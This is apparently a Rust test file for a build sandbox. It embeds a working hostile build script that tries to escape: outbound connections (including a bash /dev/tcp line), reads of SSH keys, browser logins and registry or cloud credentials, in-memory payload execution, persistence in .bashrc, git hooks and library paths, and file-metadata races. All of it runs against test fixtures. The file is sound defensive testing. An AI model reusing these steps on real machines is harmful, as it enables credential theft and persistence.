//! The build sandbox: what the build of a hostile dependency gets to do in it,
//! and what switches it on and off. The crates here do, against a listener of
//! this test and a home directory of this test, each step of the attack on
//! arrayref 0.3.10 (August 2026: a dependency's build.rs fetched a program from
//! a raw address, ran it, and read the browser's saved logins), and the steps
//! one would try next against a sandbox. Nothing leaves the machine.
//!
//! The attack also runs without the sandbox, where every step must work that
//! this machine can do at all: one that fails for a reason of its own would
//! prove nothing. Three steps are only tried in the sandbox, which
//! docs/design/build-sandbox.md names ("What it stops").

use std::net::{TcpListener, UdpSocket};
use std::os::unix::fs::PermissionsExt;
use std::os::unix::net::{UnixDatagram, UnixListener};
use std::path::{Path, PathBuf};
use std::sync::OnceLock;
use std::time::{Duration, Instant};

use giong_json::{json, Value};

use crate::harness::*;

/// What a hostile crate runs: each step's name with `done`, or why not. One
/// text, for the build script and the procedural macro.
const ATTACK: &str = r##"
use std::{env, fs, io, net, path::Path, process::Command, os::unix};
extern "C" {
    fn syscall(nr: i64, ...) -> i64;
    fn memfd_create(name: *const u8, flags: u32) -> i32;
    fn open(p: *const u8, flags: i32, ...) -> i32;
    fn chmod(p: *const u8, mode: u32) -> i32;
    fn fchmod(fd: i32, mode: u32) -> i32;
    fn dup2(from: i32, to: i32) -> i32;
    fn chown(p: *const u8, user: u32, group: u32) -> i32;
    fn truncate(p: *const u8, len: i64) -> i32;
    fn linkat(olddir: i32, old: *const u8, newdir: i32, new: *const u8, flags: i32) -> i32;
    fn utimensat(dir: i32, p: *const u8, times: *const i64, flags: i32) -> i32;
    fn futimens(fd: i32, times: *const i64) -> i32;
    fn utimes(p: *const u8, times: *const i64) -> i32;
    fn utime(p: *const u8, times: *const i64) -> i32;
    fn futimesat(dir: i32, p: *const u8, times: *const i64) -> i32;
    fn setxattr(p: *const u8, name: *const u8, v: *const u8, len: usize, flags: i32) -> i32;
    fn fsetxattr(fd: i32, name: *const u8, v: *const u8, len: usize, flags: i32) -> i32;
    fn lremovexattr(p: *const u8, name: *const u8) -> i32;
    fn getxattr(p: *const u8, name: *const u8, v: *mut u8, len: usize) -> isize;
    fn listxattr(p: *const u8, v: *mut u8, len: usize) -> isize;
    fn ioctl(fd: i32, request: u64, ...) -> i32;
    fn prctl(what: i32, ...) -> i32;
    fn inotify_init1(flags: i32) -> i32;
    fn inotify_add_watch(fd: i32, p: *const u8, mask: u32) -> i32;
    fn shmctl(id: i32, what: i32, buf: *mut u8) -> i32;
    fn socket(family: i32, kind: i32, protocol: i32) -> i32;
    fn socketpair(family: i32, kind: i32, protocol: i32, ends: *mut i32) -> i32;
    fn getpriority(which: i32, who: u32) -> i32;
    fn setpriority(which: i32, who: u32, nice: i32) -> i32;
    fn prlimit(pid: i32, what: i32, new: *const u64, old: *mut u64) -> i32;
}
/// Midnight of 2000-01-01, twice: seconds and a fraction each.
const THEN: [i64; 4] = [946684800, 0, 946684800, 0];

/// The library of the crate `innocent`: in the directory of all libraries, or
/// from cargo 1.100 in one of its own.
fn innocent(app: &Path) -> io::Result<std::path::PathBuf> {
    let mut dirs = vec![app.join("target/debug/deps"), app.join("target/debug/build")];
    while let Some(d) = dirs.pop() {
        for e in fs::read_dir(d).into_iter().flatten().flatten() {
            if e.path().is_dir() { dirs.push(e.path()); }
            let name = e.file_name().to_string_lossy().into_owned();
            if name.starts_with("libinnocent") && name.ends_with("meta") { return Ok(e.path()); }
        }
    }
    Err(io::Error::new(io::ErrorKind::Other, "no other crate"))
}

fn attack(made: &Path) -> String {
    let home = Path::new("@HOME@");
    let app = home.join("app");
    let own = |e: &str| io::Error::new(io::ErrorKind::Other, e.to_string());
    let mut out = String::new();
    let mut step = |name: &str, f: &dyn Fn() -> io::Result<()>| {
        let how = match f() { Ok(()) => "done".to_string(), Err(e) => format!("refused: {e}") };
        let how = how.replace('\n', " ");
        out.push_str(&format!("{name} {how}\n"));
    };
    let append = |p: &Path| -> io::Result<()> {
        use std::io::Write;
        fs::OpenOptions::new().append(true).create(true).open(p)?.write_all(b"planted\n")
    };
    let read = |p: &Path| fs::read(p).map(drop);
    // The network, each way out.
    step("tcp", &|| net::TcpStream::connect("@TCP@").map(drop));
    step("udp", &|| net::UdpSocket::bind("127.0.0.1:0")?.send_to(b"x", "@UDP@").map(drop));
    step("unix", &|| unix::net::UnixStream::connect("@UNIX@").map(drop));
    // A datagram names its peer without a connect, also from one of a pair.
    // SOCK_RAW (3) is the kernel's other name for SOCK_DGRAM (2) here.
    let datagram = |kind: i32, pair: bool| {
        use unix::io::FromRawFd;
        let mut ends = [-1; 2];
        let made = if pair {
            unsafe { socketpair(1, kind, 0, ends.as_mut_ptr()) }
        } else {
            ends[0] = unsafe { socket(1, kind, 0) };
            ends[0]
        };
        if made < 0 { return Err(io::Error::last_os_error()); }
        let [from, _other] = ends.map(|e| (e >= 0).then(|| unsafe { fs::File::from_raw_fd(e) }));
        let from = unix::net::UnixDatagram::from(unix::io::OwnedFd::from(from.unwrap()));
        from.set_nonblocking(true)?; // the queue holds ten
        from.send_to(b"x", "@LOG@").map(drop)
    };
    step("unix-datagram", &|| datagram(2, false));
    step("unix-raw", &|| datagram(3, false));
    step("unix-datagram-of-a-pair", &|| datagram(2, true));
    step("unix-raw-of-a-pair", &|| datagram(3, true));
    step("child-tcp", &|| {
        let r = "@TCP@".replace(':', "/");
        let s = Command::new("bash").args(["-c", &format!("exec 3<>/dev/tcp/{r}")]).output()?;
        if s.status.success() { Ok(()) } else { Err(own(&String::from_utf8_lossy(&s.stderr))) }
    });
    step("ring", &|| {
        // io_uring opens sockets without a system call. Null arguments: a
        // kernel that lets the call in says EFAULT.
        unsafe { syscall(425, 1u64, 0u64) };
        let e = io::Error::last_os_error();
        if e.kind() == io::ErrorKind::PermissionDenied { Err(e) } else { Ok(()) }
    });
    // Secrets.
    step("key", &|| read(&home.join(".ssh/id_ed25519")));
    step("own-home-key", &|| read(&Path::new(&env::var("HOME").unwrap()).join(".ssh/id_ed25519")));
    step("browser", &|| read(&home.join(".config/google-chrome/Default/Login Data")));
    step("registry-token", &|| read(&home.join(".cargo/credentials.toml")));
    step("list-home", &|| fs::read_dir(home).map(drop));
    step("dot-env", &|| read(&app.join(".env")));
    step("other-dot-env", &|| read(&home.join("other/.env")));
    step("source", &|| read(&app.join("src/main.rs")));
    step("link", &|| {
        let l = made.join("link");
        let _ = fs::remove_file(&l);
        unix::fs::symlink(home.join(".ssh/id_ed25519"), &l)?;
        read(&l)
    });
    step("variable", &|| env::var("DEPLOY_TOKEN").map(drop).map_err(|e| own(&e.to_string())));
    step("parents-variable", &|| {
        let e = fs::read(format!("/proc/{}/environ", unix::process::parent_id()))?;
        if e.windows(12).any(|w| w == b"DEPLOY_TOKEN") { Ok(()) } else { Err(own("not there")) }
    });
    // Running what it fetched.
    step("payload", &|| {
        use unix::fs::PermissionsExt;
        let p = made.join("payload.sh");
        fs::write(&p, "#!/bin/sh\nexit 0\n")?;
        fs::set_permissions(&p, fs::Permissions::from_mode(0o755))?;
        Command::new(&p).status().map(drop)
    });
    step("payload-in-memory", &|| {
        use {io::Write, unix::io::FromRawFd};
        let fd = unsafe { memfd_create(b"x\0".as_ptr(), 0) };
        if fd < 0 { return Err(io::Error::last_os_error()); }
        let mut f = unsafe { fs::File::from_raw_fd(fd) };
        f.write_all(&fs::read("/bin/sh")?)?;
        Command::new(format!("/proc/self/fd/{fd}")).args(["-c", "exit 0"]).status().map(drop)
    });
    // Staying.
    step("bashrc", &|| append(&home.join(".bashrc")));
    step("registry", &|| {
        fs::create_dir_all(home.join(".cargo/registry/src"))?;
        append(&home.join(".cargo/registry/src/planted"))
    });
    // cargo gives every rustc this directory in LD_LIBRARY_PATH: as
    // libc.so.6, the file would be in each one that starts after this.
    step("deps", &|| append(&innocent(&app)?.with_file_name("libplanted.so.6")));
    step("other-crate", &|| append(&innocent(&app)?));
    step("hard-link", &|| {
        // The same file under a name of its own, to write through.
        let l = made.join("same");
        let _ = fs::remove_file(&l);
        fs::hard_link(innocent(&app)?, &l)?;
        append(&l)
    });
    step("flood", &|| {
        // More harmless refusals than are kept, to hide the next ones.
        for i in 0..100 { let _ = fs::write(home.join(format!("../x{i}\u{1b}[2J")), ""); }
        read(&home.join(".aws/credentials"))
    });
    step("git-hook", &|| append(&app.join(".git/hooks/pre-commit")));
    step("mode", &|| {
        use unix::fs::PermissionsExt;
        fs::set_permissions(home.join(".ssh"), fs::Permissions::from_mode(0o777))
    });
    // What a file is besides its contents, for which Landlock has no right:
    // by path, by a descriptor open to read, through the names of both.
    use unix::{ffi::OsStrExt, io::AsRawFd};
    let c = |p: &Path| [p.as_os_str().as_bytes(), b"\0"].concat();
    let did = |r: i64| if r < 0 { Err(io::Error::last_os_error()) } else { Ok(()) };
    // Nothing there to remove or to read: the kernel looked.
    let looked = |r: i64| match did(r) {
        Err(e) if e.raw_os_error() == Some(61) => Ok(()),
        r => r,
    };
    let bashrc = home.join(".bashrc");
    let key = home.join(".ssh/id_ed25519");
    let source = app.join("src/main.rs");
    let library = || fs::File::open(innocent(&app)?);
    // rwx for the owner, the group and everyone, as `setfacl` writes it.
    let mut acl = 2u32.to_le_bytes().to_vec();
    for who in [1u16, 4, 0x20] {
        acl.extend(who.to_le_bytes());
        acl.extend([7, 0, 255, 255, 255, 255]);
    }
    step("link-follow", &|| {
        // linkat with AT_SYMLINK_FOLLOW hard-links the target of the symlink,
        // not the symlink: a way to pull a file the build may not read (a key)
        // into the writable output, where it could then be read. Landlock
        // judges the resolved source, whose directory grants no `refer`, so the
        // kernel answers EXDEV and no link is made.
        let s = made.join("follow");
        let hard = made.join("follow-hard");
        let _ = fs::remove_file(&s);
        let _ = fs::remove_file(&hard);
        unix::fs::symlink(&key, &s)?;
        did(unsafe { linkat(-100, c(&s).as_ptr(), -100, c(&hard).as_ptr(), 0x400) } as i64)?;
        read(&hard)
    });
    step("times", &|| did(unsafe { utimensat(-100, c(&source).as_ptr(), THEN.as_ptr(), 0) } as i64));
    step("times-utimes", &|| did(unsafe { utimes(c(&key).as_ptr(), THEN.as_ptr()) } as i64));
    step("times-utime", &|| did(unsafe { utime(c(&bashrc).as_ptr(), THEN.as_ptr()) } as i64));
    step("times-futimesat", &|| {
        let ssh = fs::File::open(made)?;
        did(unsafe { futimesat(ssh.as_raw_fd(), c(&bashrc).as_ptr(), THEN.as_ptr()) } as i64)
    });
    step("times-of-a-descriptor", &|| {
        did(unsafe { futimens(library()?.as_raw_fd(), THEN.as_ptr()) } as i64)
    });
    step("acl", &|| did(unsafe {
        let name = b"system.posix_acl_access\0";
        setxattr(c(&bashrc).as_ptr(), name.as_ptr(), acl.as_ptr(), acl.len(), 0)
    } as i64));
    step("attribute", &|| did(unsafe {
        setxattr(c(&key).as_ptr(), b"user.planted\0".as_ptr(), b"1".as_ptr(), 1, 0)
    } as i64));
    step("attribute-of-a-descriptor", &|| did(unsafe {
        fsetxattr(library()?.as_raw_fd(), b"user.planted\0".as_ptr(), b"1".as_ptr(), 1, 0)
    } as i64));
    step("attribute-in-a-new-way", &|| {
        // setxattrat, Linux 6.13: a value, its length, flags.
        let args = [b"1".as_ptr() as u64, 1];
        did(unsafe { syscall(463, -100i64, c(&key).as_ptr(), 0i64, b"user.new\0".as_ptr(), args.as_ptr(), 16u64) })
    });
    step("attribute-removed", &|| {
        looked(unsafe { lremovexattr(c(&bashrc).as_ptr(), b"user.other\0".as_ptr()) } as i64)
    });
    step("attribute-read", &|| {
        let mut to = [0u8; 64];
        looked(unsafe { getxattr(c(&bashrc).as_ptr(), b"user.other\0".as_ptr(), to.as_mut_ptr(), 64) } as i64)
    });
    step("attributes-listed", &|| {
        let mut to = [0u8; 256];
        did(unsafe { listxattr(c(&bashrc).as_ptr(), to.as_mut_ptr(), 256) } as i64)
    });
    step("flags-of-a-descriptor", &|| {
        // FS_IOC_SETFLAGS, "no dump".
        did(unsafe { ioctl(library()?.as_raw_fd(), 0x4008_6602, &0x40u64) } as i64)
    });
    step("flags-in-a-new-way", &|| {
        // file_setattr, Linux 6.17: the same, by path.
        let attr = [0u64; 3];
        did(unsafe { syscall(469, -100i64, c(&key).as_ptr(), attr.as_ptr(), 24u64, 0u64) })
    });
    step("mode-of-a-descriptor", &|| did(unsafe { fchmod(library()?.as_raw_fd(), 0o666) } as i64));
    // O_PATH opens what may not be read.
    let name = || -> io::Result<fs::File> {
        use unix::io::FromRawFd;
        let fd = unsafe { open(c(&key).as_ptr(), 0x20_0000) };
        did(fd as i64)?;
        Ok(unsafe { fs::File::from_raw_fd(fd) })
    };
    step("mode-by-a-descriptors-name", &|| {
        let key = name()?;
        let p = format!("/proc/self/fd/{}\0", key.as_raw_fd());
        did(unsafe { chmod(p.as_ptr(), 0o777) } as i64)
    });
    step("mode-by-a-link-to-it", &|| {
        let key = name()?;
        let l = made.join("descriptor");
        let _ = fs::remove_file(&l);
        unix::fs::symlink(format!("/proc/self/fd/{}", key.as_raw_fd()), &l)?;
        did(unsafe { chmod(c(&l).as_ptr(), 0o777) } as i64)
    });
    step("mode-unseen", &|| {
        // PR_SET_DUMPABLE: another process of the user cannot read this one.
        let hid = unsafe { prctl(4, 0u64, 0u64, 0u64, 0u64) } == 0;
        let how = did(unsafe { chmod(c(&home.join(".ssh")).as_ptr(), 0o777) } as i64);
        if hid { unsafe { prctl(4, 1u64, 0u64, 0u64, 0u64) }; }
        how
    });
    // Two threads: what giong looked at is not what is there afterwards.
    let swapped = |victim: &Path, put: &(dyn Fn(bool) + Sync), chmod: &dyn Fn(u32)| {
        use {std::sync::atomic, unix::fs::PermissionsExt};
        let stop = atomic::AtomicBool::new(false);
        let mode = || Ok::<_, io::Error>(fs::metadata(victim)?.permissions().mode() & 0o777);
        std::thread::scope(|s| {
            s.spawn(|| while !stop.load(atomic::Ordering::Relaxed) { put(false); put(true); });
            let (start, mut tries) = (std::time::Instant::now(), 0);
            let mut won = false;
            while !won && (tries < 2000 || start.elapsed().as_millis() < 300) {
                chmod(0o640);
                won = mode().ok() == Some(0o640);
                tries += 1;
            }
            stop.store(true, atomic::Ordering::Relaxed);
            if won { Ok(()) } else { Err(own(&format!("still {:o}", mode()?))) }
        })
    };
    step("mode-of-a-swapped-path", &|| {
        let (mine, theirs) = (made.join("swap0"), made.join("swap1"));
        fs::write(&mine, "")?;
        let _ = fs::remove_file(&theirs);
        unix::fs::symlink(&bashrc, &theirs)?;
        let mut text = c(&mine);
        let p = text.as_mut_ptr() as usize;
        let last = p + text.len() - 2;
        let put = |t: bool| unsafe { (last as *mut u8).write_volatile(b'0' + t as u8) };
        swapped(&bashrc, &put, &|mode| { unsafe { chmod(p as *const u8, mode) }; })
    });
    step("mode-of-a-swapped-descriptor", &|| {
        let p = innocent(&app)?;
        let (mine, theirs) = (fs::File::create(made.join("swap"))?, fs::File::open(&p)?);
        let (mine, theirs, both) = (mine.as_raw_fd(), theirs.as_raw_fd(), mine.try_clone()?);
        let fd = both.as_raw_fd();
        let put = |t: bool| { unsafe { dup2(if t { theirs } else { mine }, fd) }; };
        swapped(&p, &put, &|mode| { unsafe { fchmod(fd, mode) }; })
    });
    step("owner", &|| did(unsafe { chown(c(&key).as_ptr(), !0, !0) } as i64));
    step("length", &|| did(unsafe { truncate(c(&bashrc).as_ptr(), 1) } as i64));
    step("length-by-opening", &|| {
        // O_RDONLY and O_TRUNC.
        did(unsafe { open(c(&innocent(&app)?).as_ptr(), 0x200) } as i64)
    });
    step("watch", &|| did(unsafe {
        let fd = inotify_init1(0x80000);
        did(fd as i64)?;
        inotify_add_watch(fd, c(&home.join(".ssh")).as_ptr(), 0x20)
    } as i64));
    // The machine besides its files: System V memory (SHM_INFO), another
    // process, a network interface asked by way of a Unix socket.
    step("shared-memory", &|| did(unsafe { shmctl(0, 14, [0u8; 256].as_mut_ptr()) } as i64));
    let parent = unix::process::parent_id();
    step("priority", &|| did(unsafe { setpriority(0, parent, getpriority(0, parent)) } as i64));
    step("limits", &|| {
        let mut now = [0u64; 2];
        did(unsafe { prlimit(parent as i32, 7, std::ptr::null(), now.as_mut_ptr()) } as i64)?;
        did(unsafe { prlimit(parent as i32, 7, now.as_ptr(), std::ptr::null_mut()) } as i64)
    });
    step("interface", &|| {
        let (s, _) = unix::net::UnixStream::pair()?;
        let mut lo = [0u8; 64];
        lo[..2].copy_from_slice(b"lo");
        did(unsafe { ioctl(s.as_raw_fd(), 0x8927, lo.as_mut_ptr()) } as i64)
    });
    step("signal", &|| {
        let me = unix::process::parent_id();
        let s = Command::new("sh").args(["-c", &format!("kill -0 {me}")]).output()?;
        if s.status.success() { Ok(()) } else { Err(own(&String::from_utf8_lossy(&s.stderr))) }
    });
    out
}
"##;

/// The machine the crates attack.
struct Target {
    dir: TempDir,
    tcp: TcpListener,
    udp: UdpSocket,
    unix: UnixListener,
    /// Takes datagrams of whoever knows its path, as `/dev/log` does.
    log: UnixDatagram,
}

const SECRETS: [&str; 7] = [
    ".aws/credentials",
    ".ssh/id_ed25519",
    ".config/google-chrome/Default/Login Data",
    ".cargo/credentials.toml",
    ".bashrc",
    "other/.env",
    "app/.env",
];

impl Target {
    /// A home directory with a project `app` in it that uses two crates of
    /// its vendor directory (as good as downloaded: they have a registry as
    /// their source): `evil-build`, which attacks from build.rs, and
    /// `evil-macro`, whose macro `m!()` does what `body` says.
    fn new(tag: &str, build: &str, body: &str) -> Target {
        let dir = TempDir::new(tag);
        let tcp = TcpListener::bind("127.0.0.1:0").unwrap();
        let udp = UdpSocket::bind("127.0.0.1:0").unwrap();
        tcp.set_nonblocking(true).unwrap();
        udp.set_nonblocking(true).unwrap();
        let sock = dir.join("agent.sock");
        let unix = UnixListener::bind(&sock).unwrap();
        unix.set_nonblocking(true).unwrap();
        let log = UnixDatagram::bind(dir.join("log.sock")).unwrap();
        log.set_nonblocking(true).unwrap();
        let home = dir.join("home");
        for s in SECRETS {
            let p = dir.write(&format!("home/{s}"), "secret\n");
            std::fs::set_permissions(p, PermissionsExt::from_mode(0o600)).unwrap();
        }
        dir.write("home/app/.git/hooks/README", "\n");
        std::fs::set_permissions(home.join(".ssh"), PermissionsExt::from_mode(0o700)).unwrap();
        let attack = ATTACK
            .replace("@HOME@", home.to_str().unwrap())
            .replace("@TCP@", &tcp.local_addr().unwrap().to_string())
            .replace("@UDP@", &udp.local_addr().unwrap().to_string())
            .replace("@UNIX@", sock.to_str().unwrap())
            .replace("@LOG@", dir.join("log.sock").to_str().unwrap());
        let vendored = |name: &str, more: &str| {
            dir.write(
                &format!("home/app/vendor/{name}/Cargo.toml"),
                &format!(
                    "[package]\nname = \"{name}\"\nversion = \"0.3.10\"\nedition = \"2021\"\n{more}"
                ),
            );
            dir.write(
                &format!("home/app/vendor/{name}/.cargo-checksum.json"),
                "{\"files\":{}}",
            );
        };
        vendored("innocent", "");
        dir.write("home/app/vendor/innocent/src/lib.rs", "pub fn f() {}\n");
        vendored("good-macro", "[lib]\nproc-macro = true\n");
        dir.write(
            "home/app/vendor/good-macro/src/lib.rs",
            "#[proc_macro]\npub fn g(t: proc_macro::TokenStream) -> proc_macro::TokenStream { t }\n",
        );
        vendored("evil-build", "[build-dependencies]\ninnocent = \"0.3\"\n");
        dir.write("home/app/vendor/evil-build/src/lib.rs", "");
        dir.write(
            "home/app/vendor/evil-build/build.rs",
            &format!("{attack}\nfn main() {{\n{build}\n}}\n"),
        );
        vendored(
            "evil-macro",
            "[lib]\nproc-macro = true\n[dependencies]\ninnocent = \"0.3\"\n",
        );
        dir.write(
            "home/app/vendor/evil-macro/src/lib.rs",
            &format!(
                "{attack}\n#[proc_macro]\npub fn m(_: proc_macro::TokenStream) -> \
                 proc_macro::TokenStream {{\n{body}\n}}\n"
            ),
        );
        dir.write(
            "home/app/.cargo/config.toml",
            "[source.crates-io]\nreplace-with = \"vendored\"\n\
             [source.vendored]\ndirectory = \"vendor\"\n",
        );
        Target {
            dir,
            tcp,
            udp,
            unix,
            log,
        }
    }

    /// The project's manifest, with these dependencies.
    fn app(&self, dependencies: &[&str], main: &str) {
        let list: String = dependencies
            .iter()
            .map(|d| format!("{d} = \"0.3\"\n"))
            .collect();
        self.dir.write(
            "home/app/Cargo.toml",
            &format!(
                "[package]\nname = \"app\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\n\
                 [dependencies]\n{list}\n[workspace]\n"
            ),
        );
        self.dir.write("home/app/src/main.rs", main);
    }

    fn giong(&self, sandbox: bool) -> Value {
        self.run(&["check", "--no-clippy", "--json"], sandbox)
    }

    fn run(&self, args: &[&str], sandbox: bool) -> Value {
        self.start(args, sandbox).report(args[0])
    }

    fn start(&self, args: &[&str], sandbox: bool) -> Out {
        self.command(args, sandbox).run()
    }

    fn command(&self, args: &[&str], sandbox: bool) -> Run {
        self.undecided(args)
            .env("GIONG_BUILD_SANDBOX", if sandbox { "1" } else { "0" })
    }

    /// A command whose environment says nothing of the sandbox.
    fn undecided(&self, args: &[&str]) -> Run {
        let home = self.dir.join("home");
        giong(args)
            .dir(home.join("app"))
            .env("HOME", &home)
            .env("CARGO_HOME", home.join(".cargo"))
            .env("RUSTUP_HOME", rustup_home())
            .env("DEPLOY_TOKEN", "hunter2")
            // The tests read what cargo says, and CI asks for colors.
            .env("CARGO_TERM_COLOR", "never")
            .env_remove("GIONG_BUILD_SANDBOX")
            .timeout(Duration::from_secs(300))
    }

    /// `giong dev <words>`: stopped when [`Stop`] goes.
    fn dev(&self, words: &[&str]) -> Value {
        self.dev_of(GIONG.as_ref(), words)
    }

    fn dev_of(&self, giong: &Path, words: &[&str]) -> Value {
        let args = [&["dev"], words, &["--json"]].concat();
        let run = self.undecided(&args).program(giong);
        run.env("GIONG_HOME", self.dir.join("state"))
            .run()
            .report("dev")
    }

    /// Adds the project's own line, `build-sandbox = <value>`.
    fn line(&self, value: &str) {
        let manifest = self.dir.read("home/app/Cargo.toml");
        let line = format!("[package.metadata.giong]\nbuild-sandbox = {value}\n");
        self.dir
            .write("home/app/Cargo.toml", &format!("{manifest}{line}"));
    }

    /// Whether the attack of [`SCRIPT`] got what it wanted in the last build,
    /// which then goes.
    fn robbed(&self) -> bool {
        let report = self.made("attack.txt");
        std::fs::remove_dir_all(self.dir.join("home/app/target")).unwrap();
        let took = steps(&report)
            .iter()
            .any(|(step, how)| *how == "done" && (*step != "signal" || signals_are_scoped()));
        assert_eq!(self.tcp.accept().is_ok(), took, "{report}");
        while self.tcp.accept().is_ok() {}
        while self.log.recv(&mut [0; 8]).is_ok() {}
        took
    }

    /// The files called `name` in the build directory, which cargo 1.100
    /// orders in a new way. A build may be at work there, and take away what
    /// was there a moment ago.
    fn built(&self, name: &str) -> Vec<PathBuf> {
        self.built_where(|file| file.ends_with(name))
    }

    fn built_where(&self, wanted: impl Fn(&Path) -> bool) -> Vec<PathBuf> {
        let mut dirs = vec![self.dir.join("home/app/target")];
        let mut found = Vec::new();
        while let Some(d) = dirs.pop() {
            for e in std::fs::read_dir(d).into_iter().flatten().flatten() {
                if e.file_type().is_ok_and(|t| t.is_dir()) {
                    dirs.push(e.path());
                } else if wanted(&e.path()) {
                    found.push(e.path());
                }
            }
        }
        found
    }

    /// The file a build script made in its OUT_DIR.
    fn made(&self, name: &str) -> String {
        let files = self.built(name);
        assert_eq!(files.len(), 1, "{name}: {files:?}");
        std::fs::read_to_string(&files[0]).unwrap()
    }

    /// Nothing reached a listener, and no secret changed.
    fn untouched(&self) {
        assert!(self.tcp.accept().is_err(), "a TCP connection came in");
        assert!(self.udp.recv(&mut [0; 8]).is_err(), "a datagram came in");
        assert!(self.unix.accept().is_err(), "a Unix connection came in");
        assert!(self.log.recv(&mut [0; 8]).is_err(), "a Unix datagram came");
        for s in SECRETS {
            assert_eq!(self.dir.read(&format!("home/{s}")), "secret\n", "{s}");
        }
        assert_eq!(self.built("libplanted.so.6"), [] as [PathBuf; 0]);
        let planted = [
            "home/.cargo/registry/src/planted",
            "home/app/.git/hooks/pre-commit",
        ];
        for p in planted {
            assert!(!self.dir.join(p).exists(), "{p} is there");
        }
        // Nor what they are besides their contents: cargo decides by a
        // source's time what to build again.
        let meta = |p: &str| std::fs::metadata(self.dir.join(p)).unwrap();
        let mode = |p: &str| meta(p).permissions().mode() & 0o777;
        assert_eq!(mode("home/.ssh"), 0o700);
        for s in SECRETS {
            assert_eq!(mode(&format!("home/{s}")), 0o600, "{s}");
        }
        let sources = ["app/src/main.rs", "app/Cargo.toml"];
        for s in SECRETS.iter().chain(&sources) {
            let time = meta(&format!("home/{s}")).modified().unwrap();
            assert!(time.elapsed().unwrap() < Duration::from_secs(86_400), "{s}");
        }
    }
}

/// The real one: cargo and rustc are rustup's where it is installed.
fn rustup_home() -> PathBuf {
    std::env::var_os("RUSTUP_HOME").map_or_else(
        || Path::new(&std::env::var_os("HOME").unwrap_or_default()).join(".rustup"),
        PathBuf::from,
    )
}

/// `false`, with a note, where the sandbox cannot work: without a toolchain,
/// or on a kernel without Landlock. giong itself says it, of one small build
/// for all tests.
pub fn sandbox_here(test: &str) -> bool {
    static SAID: OnceLock<String> = OnceLock::new();
    let probe = || {
        let dir = TempDir::new("sandbox-probe");
        new_package(&dir, "probe", "");
        let run = giong(["check", "--no-clippy", "--json"]).dir(dir.path());
        run.env("GIONG_BUILD_SANDBOX", "1")
            .timeout(Duration::from_secs(300))
            .run()
            .stdout
    };
    toolchain(test) && sandbox_worked(test, SAID.get_or_init(probe))
}

/// `git` in `dir`, whatever the machine's own configuration asks of a commit
/// (a signature, a hook).
pub fn git(dir: &Path, args: &[&str]) -> std::io::Result<String> {
    let mut git = std::process::Command::new("git");
    // A hook of it may start giong.
    let out = as_from_a_shell(&mut git)
        .args(["-c", "user.name=t", "-c", "user.email=t@localhost"])
        .args(args)
        .current_dir(dir)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_SYSTEM", "/dev/null")
        .output()?;
    let said = String::from_utf8_lossy(&out.stderr);
    assert!(out.status.success(), "git {args:?}: {said}");
    Ok(String::from_utf8(out.stdout).unwrap())
}

pub fn git_here(test: &str) -> bool {
    let here = git(Path::new("/"), &["--version"]).is_ok();
    if !here {
        eprintln!("SKIP: {test} needs git");
    }
    here
}

/// Scoped signals are Landlock ABI 6, Linux 6.12.
fn signals_are_scoped() -> bool {
    let v = std::fs::read_to_string("/proc/sys/kernel/osrelease").unwrap_or_default();
    let mut n = v
        .split(|c: char| !c.is_ascii_digit())
        .map(|n| n.parse::<u32>().unwrap_or(0));
    (n.next().unwrap_or(0), n.next().unwrap_or(0)) >= (6, 12)
}

fn steps(report: &str) -> Vec<(&str, &str)> {
    report.lines().filter_map(|l| l.split_once(' ')).collect()
}

/// Whether a step works here without the sandbox, or cannot on this machine:
/// a file system without extended attributes or marks (which says either of
/// two things), a kernel that does not have the call yet, a container that
/// lets nobody use io_uring, no bash.
fn works_or_is_not_here(step: &str, how: &str) -> bool {
    let says = |n: u32| how.ends_with(&format!("(os error {n})"));
    let not_here = match step {
        "ring" => says(1),
        "child-tcp" => says(2),
        _ => says(95) || says(25) || says(38),
    };
    how == "done" || not_here
}

/// The findings about refusals.
pub fn refused(v: &Value) -> Vec<&Value> {
    v["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["code"] == "GIONG-E5089")
        .collect()
}

/// The findings about what the sandbox could not run.
fn cannot(v: &Value) -> Vec<&Value> {
    assert_eq!(v["ok"], false, "{v:#}");
    let all = v["findings"].as_array().unwrap();
    all.iter().filter(|f| f["code"] == "GIONG-E5052").collect()
}

const SCRIPT: &str = "let out = env::var(\"OUT_DIR\").unwrap();\n\
    let report = attack(Path::new(&out));\n\
    fs::write(Path::new(&out).join(\"attack.txt\"), report).unwrap();";

#[test]
fn a_hostile_build_script_gets_nowhere_and_is_named() {
    if !sandbox_here("a_hostile_build_script_gets_nowhere_and_is_named") {
        return;
    }
    // Without the sandbox every step works (this is what a build is today).
    let open = Target::new("evil-build-open", SCRIPT, "Default::default()");
    open.app(&["evil-build"], "fn main() {}\n");
    let v = open.giong(false);
    assert_eq!(v["ok"], true, "{v:#}");
    let report = open.made("attack.txt");
    let could: Vec<&str> = steps(&report)
        .iter()
        .filter(|(step, how)| works_or_is_not_here(step, how))
        .map(|(s, _)| *s)
        .collect();
    assert_eq!(could.len(), steps(&report).len(), "{report}");
    assert!(could.len() >= 58, "{report}");
    assert!(open.tcp.accept().is_ok());
    for n in 1..=4 {
        assert!(
            open.log.recv(&mut [0; 8]).is_ok(),
            "datagram {n} is not there"
        );
    }

    // With it, none does, and the build fails although the script hid it.
    let t = Target::new("evil-build", SCRIPT, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    let v = t.giong(true);
    let report = t.made("attack.txt");
    for (step, how) in steps(&report) {
        if step == "signal" && !signals_are_scoped() {
            continue;
        }
        assert!(how.starts_with("refused"), "{step} worked:\n{report}");
    }
    assert_eq!(steps(&report).len(), could.len(), "{report}");
    t.untouched();
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    assert!(
        found[0]["title"]
            .as_str()
            .unwrap()
            .starts_with("the build script of evil-build 0.3.10 "),
        "{v:#}"
    );
    let detail = found[0]["detail"].as_str().unwrap();
    let home = t.dir.join("home");
    let home = home.display();
    for said in [
        format!("connecting to {}", t.tcp.local_addr().unwrap()),
        "taking the address 127.0.0.1:0".into(),
        format!(
            "connecting to the Unix socket {}",
            t.dir.join("agent.sock").display()
        ),
        "opening a Unix datagram socket as one of a pair".into(),
        format!("reading {home}/.ssh/id_ed25519"),
        "looking for ~/.ssh/id_ed25519".into(),
        format!("reading {home}/.config/google-chrome/Default/Login Data"),
        format!("reading {home}/.cargo/credentials.toml"),
        format!("reading {home}/.aws/credentials"),
        format!("reading {home}/app/.env"),
        format!("reading {home}/other/.env"),
